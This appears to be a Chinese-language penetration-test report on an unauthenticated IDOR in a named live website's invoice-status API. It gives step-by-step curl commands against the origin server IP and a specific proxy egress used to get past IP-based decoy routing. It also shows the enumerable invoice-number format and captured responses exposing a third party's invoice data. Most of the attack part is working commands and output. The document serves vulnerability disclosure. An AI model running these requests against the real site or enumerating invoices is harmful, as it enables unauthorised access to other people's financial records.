# gpt.how2cs.cn /api/invoice/status 零鉴权发票详情 IDOR（invoice_no 即唯一检索键）

## 一句话结论
`GET /api/invoice/status?invoice_no=<单号>` **不需要任何 Cookie / Token / Authorization / 签名**，仅凭发票单号就返回完整发票详情：`invoice_title`（真实单位/个人抬头）、`total_amount`、`issued_at` / `submitted_at`、`pdf_available`、`status` / `status_text`。
并且 `contact_info`（归属参数，手机号）**既不参与鉴权也不参与过滤** —— 换手机号、完全不传，响应逐字节相同（同 md5）。属可枚举的零鉴权访问控制验证读取（IDOR）。

判据分叉（真查库，不是恒真桩）：
| 输入 | 结果 |
|---|---|
| 真实单号 | 200 / 268B / md5 `891800c9cb808c6538e1d014760406f6` / `{"data":{...},"success":true}` |
| 不存在单号 | 404 / 97–100B / `{"error":"发票单号 <提交值> 不存在","query_not_found":true}` |

## 前置条件（两条，缺一不可）
1. **信道：必须命中真实实例，不能落在降级桩上**。该源站按**源 IP 分流**：
   - 直连 / 非白名单出口 → Flask 降级桩：**404 / 207B / md5 `e46c4e5e1fbc64b1bae9ebd9bcef7fcf`**（任何路径都同形，极易被误判成「接口不存在」）。
   - 本轮命中方式：经白名单出口代理（`us.arxlabs.io:3010`，出口 IP `37.66.23.107`）访问**源站 IP** `https://81.71.137.211` 并带 `Host: gpt.how2cs.cn`。
   - 真实实例窗口**间歇开启**：收尾复测即落回降级桩，说明窗口会关闭。每次请求都要用「响应是否为 207B 降级桩」逐发自检。
2. **一个存在的发票单号**（格式 `INV-<YYYYMMDD>-<4 位序号>`，规律明显，具备枚举可行性）。

## 步骤 0：门禁自检（必做，否则后面全白做）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0'  # 桌面 UA 更稳
IP=81.71.137.211; H=gpt.how2cs.cn
# 用能命中真实实例的出口（示例：带鉴权的 provider 代理），或在 curl 里配好 .curlrc
curl -sS -k -A "$UA" -H "Host: $H" "https://$IP/api/order/prices" \
  -o g0.txt -w 'http=%{http_code} size=%{size_download} md5='
md5sum g0.txt | cut -d' ' -f1
# 期望：200 / 824B / md5 d4aa29bf330f3aff2e3a13efc62d0556 / Server: nginx/1.18.0 (Ubuntu)
# 若 404 / 207B / md5 e46c4e5e1fbc64b1bae9ebd9bcef7fcf → 落在降级桩，换出口重来，别下结论
```

## 步骤 1：主判据 —— 零鉴权读真实发票
```bash
curl -sS -k -A "$UA" -H "Host: $H" \
  "https://$IP/api/invoice/status?contact_info=19900000001&invoice_no=INV-20260314-0001" \
  -o inv_s.bin -w 'http=%{http_code} size=%{size_download} md5='
md5sum inv_s.bin | cut -d' ' -f1; cat inv_s.bin
```
实测：**200 / 268B / md5 `891800c9cb808c6538e1d014760406f6`**，无 401/403、无 `Set-Cookie`、无 `Authorization`：
```json
{"data":{"invoice_no":"INV-20260314-0001",
         "invoice_title":"<REDACTED>",
         "issued_at":"2026-03-15 00:23:01",
         "pdf_available":true,
         "status":"issued",
         "status_text":"已开票",
         "submitted_at":"2026-03-14 23:59:37",
         "total_amount":348.0},
 "success":true}
```
> `invoice_title` 实测为真实单位名（本条目已脱敏）；`total_amount` 与时间原样保留作为危害证据。

## 步骤 2：IDOR 核心 —— 归属参数被忽略（三次不同输入逐字节相同）
```bash
curl -sS -k -A "$UA" -H "Host: $H" "https://$IP/api/invoice/status?contact_info=19900000002&invoice_no=INV-20260314-0001" -o inv_s2.bin -w '%{http_code} %{size_download}\n'
curl -sS -k -A "$UA" -H "Host: $H" "https://$IP/api/invoice/status?invoice_no=INV-20260314-0001"                                -o inv_s3.bin -w '%{http_code} %{size_download}\n'
md5sum inv_s.bin inv_s2.bin inv_s3.bin
```
实测三条同为 `891800c9cb808c6538e1d014760406f6` / 268B
⇒ `contact_info` 不参与鉴权也不参与归属过滤，**发票单号即唯一检索键**。这就是 IDOR 的判定条件（不是「没登录」，而是「登录/归属维度根本没被消费」）。

## 步骤 3：阴性对照 —— 排除固定桩 / 恒真响应
```bash
curl -sS -k -A "$UA" -H "Host: $H" "https://$IP/api/invoice/status?invoice_no=INV-20260314-9999"     -o inv_neg.bin  -w '%{http_code} %{size_download}\n'
curl -sS -k -A "$UA" -H "Host: $H" "https://$IP/api/invoice/status?invoice_no=ZZQPROBENOTEXIST7788" -o inv_neg2.bin -w '%{http_code} %{size_download}\n'
cat inv_neg.bin inv_neg2.bin
```
实测：
- `INV-20260314-9999` → **404 / 97B** / `{"error":"发票单号 INV-20260314-9999 不存在","query_not_found":true}`
- `ZZQPROBENOTEXIST7788` → **404 / 100B** / 回显所提交单号，长度随输入变化

⇒ 响应形态由业务逻辑决定（真查库），不是恒真桩。

## 步骤 4：危害边界（顺手探一下，别越界）
```bash
curl -sS -k -A "$UA" -H "Host: $H" \
  "https://$IP/api/invoice/download?contact_info=19900000001&invoice_no=INV-20260314-0001" \
  -w '\n[%{http_code} %{size_download}]\n'
```
实测：404 / 90B `{"error":"未找到匹配的发票单","query_not_found":true}` —— download 走另一张表/需额外条件，本单无 PDF 记录。
**未达成**：未取到 PDF 实体、未拿到下单人手机号/邮箱/税号（响应仅上述 7 个字段）、未做分页枚举或导出。

## 判据速查
| 观测 | 结论 |
|---|---|
| 200 / 268B / md5 `891800c9…` + `"success":true` | 零鉴权读到真实发票，IDOR 成立 |
| 三种 contact_info（不同号 / 不传）同 md5 | 归属参数未参与鉴权 → IDOR 核心判据成立 |
| 404 / 97–100B + `query_not_found:true` + 回显提交值 | 真查库的阴性对照有效 |
| 404 / 207B / md5 `e46c4e5e…` 对任何路径 | **降级桩**，信道未命中，结论作废 |
| 401 / 403 或 `Set-Cookie` / 要求 Authorization | 该实例有此接口但门在位，非本缺陷 |
| 返回 `pdf` 二进制或下载成功 | 升级为敏感文件直取，重新评估严重度 |

## 常见失败原因
1. **落在按源 IP 分流的降级桩**（最常见）：404 / 207B / md5 `e46c4e5e…` 对**任意路径**都同形。必须换能命中真实实例的出口（本轮为 `us.arxlabs.io:3010`，出口 `37.66.23.107`），并用 `/api/order/prices` 的 200/824B 先自检。
2. **真实窗口已关闭**：命中窗口会开合，收尾复测即落回降级桩。表现为「一会儿能读一会儿 404」，别当成限流或接口抖动。
3. **把 207B 降级桩当「接口不存在」**：这是最容易下的错结论。
4. **混淆三态**：`207B 降级桩` / `268B 真发票` / `97–100B 单号不存在`，靠 size + md5 + body 三者一起判。
5. **误以为必须带 contact_info**：不传同样命中；它既不鉴权也不过滤。
6. **以为 download 也该通**：`/api/invoice/download` 是不同数据源，404 是设计内行为，不代表 status 的结论被推翻。
7. **单号格式猜错**：`INV-<YYYYMMDD>-<4 位序号>`，日期段要与真实业务日期对得上；乱填只会拿到 404 阴性对照。

## 证伪条件
① 带/不带 `contact_info` 响应字节不同（说明归属参数被消费）→ 非 IDOR；
② 任意单号都回同一 268B 成功体 → 恒真桩，无实际读取；
③ 返回 401/403 或要求 Authorization → 门在位；
④ 只有 207B 降级桩响应 → 信道未命中，本目标不可判定（不是阴性）。

## 影响与边界
- **可达**：任一无凭据者凭发票单号读取发票抬头（真实单位/个人名）、开票金额、申请与开票时间、PDF 可用标记。单号格式规律明显，具备枚举可行性（本轮只验 1 个真实单号 + 2 个假单号，**未做枚举**）。
- **未达成**：PDF 实体（download 404）、下单人手机号/邮箱/税号、批量分页导出。
- 定 **medium**：零鉴权 + 归属校验缺失 + 真实第三方财务信息；但单次仅泄露单张发票元数据、无批量接口。
- 只读；仅使用任务既有自控手机号；未提交真实发票资料、未领券、未建单、未改状态。

## 原始请求 / 回包留档（敏感值已脱敏）

### 门禁自检（真实实例）
```http
GET /api/order/prices HTTP/1.1
Host: gpt.how2cs.cn
User-Agent: <桌面 Chrome UA>
Accept: application/json, text/plain, */*

HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json
Content-Length: 824

{"amount":179.0,"claude_amount":189.0,...}      ← md5 d4aa29bf330f3aff2e3a13efc62d0556
```

### 主判据：零鉴权读真实发票
```http
GET /api/invoice/status?contact_info=19900000001&invoice_no=INV-20260314-0001 HTTP/1.1
Host: gpt.how2cs.cn
User-Agent: <桌面 Chrome UA>
Accept: application/json, text/plain, */*

HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 268

{"data":{"invoice_no":"INV-20260314-0001","invoice_title":"<REDACTED>","issued_at":"2026-03-15 00:23:01","pdf_available":true,"status":"issued","status_text":"已开票","submitted_at":"2026-03-14 23:59:37","total_amount":348.0},"success":true}
```

### 归属参数被忽略（与上一发逐字节相同）
```http
GET /api/invoice/status?contact_info=19900000002&invoice_no=INV-20260314-0001   → 200 / 268B / md5 891800c9…
GET /api/invoice/status?invoice_no=INV-20260314-0001                             → 200 / 268B / md5 891800c9…
```

### 阴性对照
```http
GET /api/invoice/status?invoice_no=INV-20260314-9999 HTTP/1.1

HTTP/1.1 404
Content-Length: 97

{"error":"发票单号 INV-20260314-9999 不存在","query_not_found":true}
```
```http
GET /api/invoice/status?invoice_no=ZZQPROBENOTEXIST7788 HTTP/1.1

HTTP/1.1 404
Content-Length: 100

{"error":"发票单号 ZZQPROBENOTEXIST7788 不存在","query_not_found":true}
```

### 降级桩基线（信道未命中时的特征）
```http
GET /<任意路径> HTTP/1.1
Host: gpt.how2cs.cn

HTTP/1.1 404
Content-Length: 207
md5 e46c4e5e1fbc64b1bae9ebd9bcef7fcf
```